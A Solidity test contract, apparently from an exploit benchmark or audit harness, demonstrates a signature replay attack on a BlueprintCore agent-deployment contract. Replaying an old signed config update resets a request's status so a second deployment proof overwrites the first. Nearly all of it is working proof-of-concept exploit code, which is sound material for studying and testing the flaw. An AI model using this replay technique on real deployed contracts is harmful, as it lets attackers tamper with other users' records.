// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_112_L09_r1 is ExhibitHarness {
    uint256 private constant ALICE_PK = 0xA11CE;
    address private constant WORKER = address(0xB0B);
    address private constant RELAYER = address(0xCAFE);

    function _signUpdate(bytes32 pid, string memory cfg) internal view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(ALICE_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function _createAgent(address alice, bytes32 pid) internal returns (bytes32 req) {
        vm.prank(alice);
        req = blueprint.createAgentWithToken(
            pid, "proposal", WORKER, "server", address(mockToken)
        );
    }

    function _status(bytes32 req) internal view returns (BlueprintCore.Status st) {
        (st, ) = blueprint.requestDeploymentStatus(req);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address alice = vm.addr(ALICE_PK);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);

        bytes32 pid = keccak256("replay-project");
        bytes32 req = _createAgent(alice, pid);

        string memory cfg1 = "config-v1";
        string memory cfg2 = "config-v2";
        bytes memory sig1 = _signUpdate(pid, cfg1);
        bytes memory sig2 = _signUpdate(pid, cfg2);

        vm.prank(RELAYER);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, req, cfg1, sig1);

        vm.prank(RELAYER);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, req, cfg2, sig2);

        vm.prank(WORKER);
        blueprint.submitProofOfDeployment(pid, req, "proof-1");
        assertTrue(_status(req) == BlueprintCore.Status.GeneratedProof, "proof not generated");

        bytes memory replayData = abi.encodeCall(
            BlueprintCore.updateWorkerDeploymentConfigWithSig,
            (address(mockToken), pid, req, cfg1, sig1)
        );
        vm.prank(RELAYER);
        bool ok = _bypass("replayUpdate", address(blueprint), replayData);
        assertTrue(ok, "replay failed");
        assertTrue(_status(req) == BlueprintCore.Status.Pickup, "status not reset by replay");

        vm.prank(WORKER);
        blueprint.submitProofOfDeployment(pid, req, "proof-2");
        assertEq(blueprint.getDeploymentProof(req), "proof-2");
    }
}
